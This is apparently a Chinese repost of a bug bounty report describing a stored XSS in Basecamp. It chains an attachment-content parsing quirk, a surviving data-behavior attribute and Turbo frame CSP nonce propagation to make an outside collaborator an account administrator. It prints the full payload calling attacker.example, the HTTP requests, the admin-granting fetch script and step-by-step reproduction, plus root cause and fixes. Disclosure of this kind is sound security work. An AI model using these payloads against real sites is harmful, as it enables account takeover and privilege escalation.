---
title: 利用业务特性绕过各种过滤+CSP实现XSS获取$3,000赏金
url: https://mp.weixin.qq.com/s/2E66fsQUnB_1seomvlGL6g
source: Doonsec's feed
date: 2026-11-28
fetch_date: 2026-11-29T09:39:54.719341
---

# 利用业务特性绕过各种过滤+CSP实现XSS获取$3,000赏金

# 利用业务特性绕过各种过滤+CSP实现XSS获取$3,000赏金

matty69v
matty69v

北山安全

![]()

在小说阅读器读本章

去阅读

![]()

在公众号小说中沉浸阅读

**执行摘要**

某个项目中的外部协作者（O）可以存储一条消息：它渲染出来是一个正常的 YouTube 嵌入，但其 bc-attachment 的 content 属性中携带着攻击者控制的 HTML。

当另一个用户——账号管理员（A）——打开这条消息的编辑表单一次时，Lexxy 会对存储的 HTML 做归一化处理，并暴露出一个受信任的 legacy 行为。该行为会抓取攻击者控制的 HTML 并用 innerHTML 写入。随后攻击者引入一个跨源 turbo-frame；Turbo 加载其响应时，会把受害页面的 CSP nonce 赋予其中内嵌的脚本。于是 JavaScript 在 https://app.basecamp.com 这一源下执行。

该脚本读取 A 的 CSRF token，并以 A 的身份调用授予管理员权限的端点。O 由此成为 A 账号的持久管理员。该授权在受害者浏览器关闭后依然有效。

演示的最终状态为：

O: admin = true, owner = false
受害者：仍是账号 owner
受害者的 37signals 密码/身份：未被攻破

**测试账号**

所有账号、用户和内容均为我所有。

**受害管理员（A）**｜Person ID：53379754｜Basecamp 账号：6301766｜在受害账号中的权限：账号 owner/管理员

**外部攻击者（O）**｜Person ID：53489491｜Basecamp 账号：6314604｜在受害账号中的权限：一个项目中的外部协作者

**触发前（账号 6301766）：**O 仅以项目 49452064 外部协作者的身份拥有项目级访问权；没有团队、管理员、账号设置或其他项目的访问权。

**触发后（账号 6301766）：**O 持久地成为 admin: true, owner: false；可以管理管理员、人员、项目访问权和账号设置。

初始角色还从 O 的会话直接核验过：O 出现在项目参与者列表中，不在账号管理员列表中，并且从账号管理路由收到 403——包括一次直接尝试授予管理员权限的请求。

受害者仍是账号 owner。O 没有拿到 A 的密码，也没有拿到全局的 37signals 身份。

**前置条件与攻击模型**

· O 控制一个 Basecamp 账号，并且是一个受害项目中拥有发消息权限的外部协作者。

· 账号管理员 A 打开这条存储消息的编辑表单一次。

· O 控制一个 HTTPS 源，能返回开启 CORS 的 HTML 和 Turbo frame 响应。

· O 不需要受害者的密码、会话 cookie、CSRF token，也不需要第二次点击。

· 消息是存储型的。如果之后另一位受害管理员打开同一个编辑表单，同一脚本会在那位管理员的会话中执行。

**证据包**

端到端录屏是主要证据：视频 • 1.39 MiB • F7193504: video.mp4

**独立的攻击者账号**

O 登录的是独立的 Basecamp 账号 6314604。此页上可见的 Adminland 按钮属于 O 自己的账号，不是受害账号 6301766。

![](https://mmbiz.qpic.cn/mmbiz_png/pzLrtw4vAqJQD40MeviaxpibC2eftBEeDUsibDdQa0sApNTQlRxxicVQPWY8VNKwNL1RMibWCa8eakl5OANAynIXbibCfzD2Nbr6TvPLaacJ7z4vc/640?wx_fmt=png&from=appmsg)

图：O 登录独立账号 6314604（附件 F7193507）

**存储的消息渲染正常**

O 把 payload 存入受害项目。阅读视图显示的是一个正常的 YouTube 嵌入，消息署名为 H1 Outsider。

![](https://mmbiz.qpic.cn/sz_mmbiz_png/pzLrtw4vAqK9iaSiaLIiaYSLPzGPDVyGvx83VeAjVjvgkIZbcXcsoPL0WqmEcicibEtaMeUuM15fibClDxZ3yAbFJk6ywm8xibhvjicIYgDvzibflWUQ/640?wx_fmt=png&from=appmsg)

图：存储的消息在阅读视图渲染为正常 YouTube 嵌入（附件 F7193508）

**原生 JavaScript 执行**

受害者打开编辑页。Chrome 地址栏仍在 app.basecamp.com，原生对话框显示 alert(document.domain) 的结果：

app.basecamp.com

![](https://mmbiz.qpic.cn/mmbiz_png/pzLrtw4vAqKMaF527FDTBJUURmnhHlmAeXHW0GDXaA9DDicMtzcf1VoWunoTpXVWDC41aDlfia75hjwJPvrX5LRFkd8sFcqSToufau9yMSW8o/640?wx_fmt=png&from=appmsg)

图：编辑页触发原生 alert(document.domain)（附件 F7193510）

**受害会话结束后仍有持久的 Adminland 访问**

XSS 利用 A 的已认证会话给 O 授予管理员权限。受害者浏览器关闭后，O 仍能打开账号 6301766 的 Adminland。

![](https://mmbiz.qpic.cn/sz_mmbiz_png/pzLrtw4vAqISESEpmsTNBvlvZxfTGicyoF3IicbrYpIaHSiaNeBYvIQSyo6YooPVNylvBiajCQJqmqmFBUa03ePwichnECZCgQpcV6AVvhLDNymc/640?wx_fmt=png&from=appmsg)

图：受害会话结束后 O 仍可打开账号 6301766 的 Adminland（附件 F7193511）

**O 可以增删管理员**

O 行使窃得的权限，把另一名成员（demo，person 53379769）提升为管理员。列表中清楚可见 O、受害 owner 和新提升的管理员。

![](https://mmbiz.qpic.cn/mmbiz_png/pzLrtw4vAqIPY9dF18LcrpvMJQ87xDiaQEh6WOcibFribxtrpr4YdibWdU5d5ODREeAElgn4gLXcuJkSYCibicx0ZOes9w4Vdw6q42S6zcBibv7ZnI/640?wx_fmt=png&from=appmsg)

图：O 把成员 demo 提升为管理员（附件 F7193512）

**受害账号管理数据**

O 无需受害者的浏览器、cookie 或密码，就能打开受害管理员的账号管理资料页。

![](https://mmbiz.qpic.cn/sz_mmbiz_png/pzLrtw4vAqKl976QibNNfNGyicHRvUamYJhWsyOsem75CxEKATbvictjeIgUrbYQ9WqBYTSWcfibsfjxMpAVyu1TGKgRJbloCibibrupk4NAs2FoA/640?wx_fmt=png&from=appmsg)

图：O 打开受害管理员的账号管理资料页（附件 F7193513）

**攻击链**

外部账号 O（账号 6314604，person 53489491）
-> 受害项目 49452064 中的外部协作者
-> 存储一个合法的 YouTube 嵌入和隐藏的 bc-attachment content
受害管理员 A（账号 6301766，person 53379754）
-> 在编辑页打开消息 10479052766
-> Lexxy 归一化 select > option > div
-> data-behavior / data-url 在 DOMPurify 下存活
-> load\_drafts\_link 抓取攻击者 HTML 并赋值给 innerHTML
-> 攻击者插入 <turbo-frame src=attacker>
-> Turbo 加载该 frame 并把 A 的 CSP nonce 复制给其中的脚本
JavaScript 以 A 的身份在 app.basecamp.com 上运行
-> 携带 A 的 CSRF token POST /account/administratorships
-> 服务器返回 302 到 /6301766/account/administrators
-> O 成为 A 账号的持久管理员

**复现步骤**

1. 以 O 身份，确认会话挂在独立账号 6314604 上，而不是受害账号 6301766。

2. 在受害账号下创建一个正常的 YouTube 嵌入，保留服务器生成的 sgid。

3. 以 O 身份，用下面的 payload 在受害项目 49452064 中发布一条消息。

4. 以受害管理员 A 身份，打开这条存储消息的编辑 URL 一次。

5. 观察原生 alert(document.domain)，以及同源发往 /6301766/account/administratorships 的 POST。

6. 关闭受害者浏览器。验证 O 的独立账号此时已是账号 6301766 的持久管理员。

7. 以 O 身份执行一次管理员写操作：把 person 53379769 提升为管理员。

sgid 通过用 O 的已认证会话创建一个正常 YouTube 嵌入获得：

POST /6301766/embeds.json HTTP/1.1
Host: app.basecamp.com
Content-Type: application/json
X-CSRF-Token: <O's token>

{"url":"https://www.youtube.com/watch?v=dQw4w9WgXcQ"}

**Payload**

<div>H1XACCT cross-account proof</div>
<bc-attachment
sgid="YOUTUBE\_EMBED\_SGID"
content-type="embed/youtube-video"
content="&lt;select&gt;&lt;option&gt;&lt;div data-behavior=&quot;load\_drafts\_link&quot; data-url=&quot;https://attacker.example/drafts&quot;&gt;XSS&lt;/div&gt;&lt;/option&gt;&lt;/select&gt;">
</bc-attachment>
<div>H1XACCT after embed</div>

O 把这段标记作为一条普通消息的 content 值存入：

POST /6301766/buckets/49452064/message\_boards/10465121751/messages.json HTTP/1.1
Host: app.basecamp.com
Content-Type: application/json
X-CSRF-Token: <O's token>

{
"subject": "H1XACCT independent account XSS proof",
"content": "<div>...</div><bc-attachment ...></bc-attachment><div>...</div>",
"status": "active"
}

关键细节在于：嵌套的恶意标记被编码在 content 属性内部。该附件仍带有服务器生成的有效 sgid，因此阅读视图看不出任何畸形。

**受害者触发**

受害者打开：

https://app.basecamp.com/6301766/buckets/49452064/messages/10479052766/edit

攻击者的 /drafts 响应被 load\_drafts\_link 插入：

<turbo-frame
id="h1proofframe"
src="https://attacker.example/frame">
</turbo-frame>

与之匹配的 /frame 响应在一个同 ID 的 frame 内包含一段内联脚本。Turbo 加载这个开启了 CORS 的响应，并在激活脚本时提供当前页面的 nonce。

**管理员接管**

获得 nonce 授权的脚本在 https://app.basecamp.com 上运行，从页面元数据中读取受害者的 CSRF token，并调用：

const body = new URLSearchParams({ person\_id: "53489491" }).toString();

await fetch("/6301766/account/administratorships", {
method: "POST",
credentials: "same-origin",
headers: {
"Content-Type": "application/x-www-form-urlencoded",
"X-CSRF-Token": csrf
},
body
});

服务器以 302 Found 重定向回应：

/6301766/account/administrators

该授权是持久的；授予端点接受这个请求，是因为它来自受害者自己的源、且带着受害者有效的 CSRF token。

受害者浏览器关闭后，O 的独立会话显示：

{
"id": 53489491,
"admin": true,
"owner": false
}

随后 O 用自己的 cookie、在没有 A 浏览器的情况下访问了以下受害账号页面：

/6301766/account
/6301766/account/administrators
/6301766/account/people
/6301766/account/people/users/53379754/edit
/6301766/account/accesses/53379769/edit
/6301766/account/retention

O 还把 person 53379769 提升为管理员。这证明了对管理员管理平面的持久写访问，而不仅仅是只读访问或反射出来的 UI 状态。

**根因分析**

这个利用组合了四个原语：

**客户端控制的附件内容被信任。**只要附件带有有效 sgid，服务器就保留提交的 bc-attachment.content。

**Lexxy 在编辑器中重新解析该内容。**

**HTML 解析不是净化边界。**无效的 select > option > div 序列被 HTML 解析器归一化成一个活的 div，暴露出本不该被激活的属性。

**危险的 data 属性在净化下存活。**Lexxy 拦截 data-controller 和 data-action，但放行 data-behavior="load\_drafts\_link" 和攻击者控制的 data-url。

**受信任的行为最终汇入 innerHTML。**legacy 行为执行的是：

BC.fetch(element.dataset.url).then(html => element.innerHTML = html)

注入的 turbo-frame 随后被 Turbo 加载。Turbo 的 frame 处理会把页面的 CSP nonce 传播给 frame 中的脚本，从而把存储型 HTML 注入转化为同源 JavaScript 执行。应用的 CSRF 防护对此无能为力，因为脚本是从同源读取并复用了受害者合法的 token。

**观察到的证据**

· 原生对话框：app.basecamp.com

· 执行时浏览器源：https://app.basecamp.com

· 攻击者侧抓取：先 /drafts，后 /frame

· JavaScript 在受害源上执行

· 请求：

POST https://app.basecamp.com/6301766/account/administratorships
302 -> /6301766/account/administrators

· 持久化的攻击者授权：

{
"id": 53489491,
"admin": true,
"owner": false
}

· 攻击者的管理员写操作：person 53379769 从非管理员变为管理员，响应 302 到 /6301766/account/administrators。

**修复建议**

**主要修复：**

· 不要仅因 sgid 能被解析就信任客户端提交的 bc-attachment.content。应根据解析出的对象，在服务端重建附件标记。

· 在 Lexxy 中把 DOMPurify 的 ALLOW\_DATA\_ATTR 设为 false，或使用显式白名单，排除 behavior 类和携带 URL 的属性。

· 阻止 legacy 行为消费导入的附件内容中的 URL。

**纵深防御：**

· 在校验和渲染之前，把 HTML 归一化到不动点（normalize to a fixed point）。

· 不要把应用的 CSP nonce 用到源自攻击者控制的跨源 Turbo frame 的脚本上。

· 授予和移除管理员时要求升格认证（step-up authentication）。

· 增加回归测试，覆盖附件解析差异、data-behavior / data-url、跨源 frame 和 nonce 传播。

相关账号、存储的消息、攻击者隧道和管理员授权均有意保留原状，以供验证。

**影响**

一个共享项目中的外部协作者，可以在账号 owner/管理员打开一次消息编辑器时，在其已认证会话中执行任意 JavaScript。

脚本能读取 CSRF token，并以受害者身份发起已认证的同源请求。演示的最终状态是对受害账号的持久管理控制：

· 增删管理员；

· 管理账号人员；

· 编辑账号成员的项目访问权；

· 打开受害账号的管理记录；

· 访问账号级的保留（retention）设置；

· 执行受害管理员可用的其他操作。

预览时标签不可点

不喜欢

![]()

微信扫一扫
关注该公众号

知道了

...